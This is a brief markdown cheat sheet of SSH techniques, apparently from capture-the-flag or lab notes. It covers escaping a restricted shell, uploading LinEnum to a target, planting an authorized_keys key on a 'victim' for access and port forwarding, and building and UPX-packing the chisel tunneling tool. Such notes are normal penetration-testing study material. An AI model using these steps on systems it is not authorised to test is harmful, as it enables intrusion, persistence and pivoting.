### Bypass strict no bash
`ssh mindy@10.10.10.51 -t bash`

### SCP File transfer
```
# Send .sh
scp LinEnum.sh user@$ip:/tmp  
# Get file
scp file.txt remote_username@10.10.0.2:/remote/directory
scp file <remote_username>@<IPorHost>:<PathToFile>   <LocalFileLocation>
```

### Generate SSH shell and use port forward
```
# In victim
ssh-keygen -t rsa

cat id_rsa.pub > authorized_keys

chmod 600 authorized_keys

# In attacker, copy and create the private key to id_rsa

ssh patrick@10.129.136.15 -L 8080:127.0.0.1:8086 -i id_rsa

# open your browser http://localhost:8080/ OR nmap -A -p8080 -v 127.0.0.1 
```

### Config
`ls -lh /etc/ssh/sshd_config`

### DenyUsers
Try `su denyUser` instead

### Step back to ssl interactive from shell
`~C`

then do a forwarding port
```
ssh> -L 8443:127.0.0.1:8443
Forwarding port.
```

### Chisel and upx
https://www.youtube.com/watch?v=Yp4oxoQIBAM&t=1469s
```
git clone git@github.com:jpillora/chisel.git
go build -ldflags="-s -w"
upx brute chisel
du -hs chisel # See the size
```

https://0xdf.gitlab.io/2019/01/28/pwk-notes-tunneling-update1.html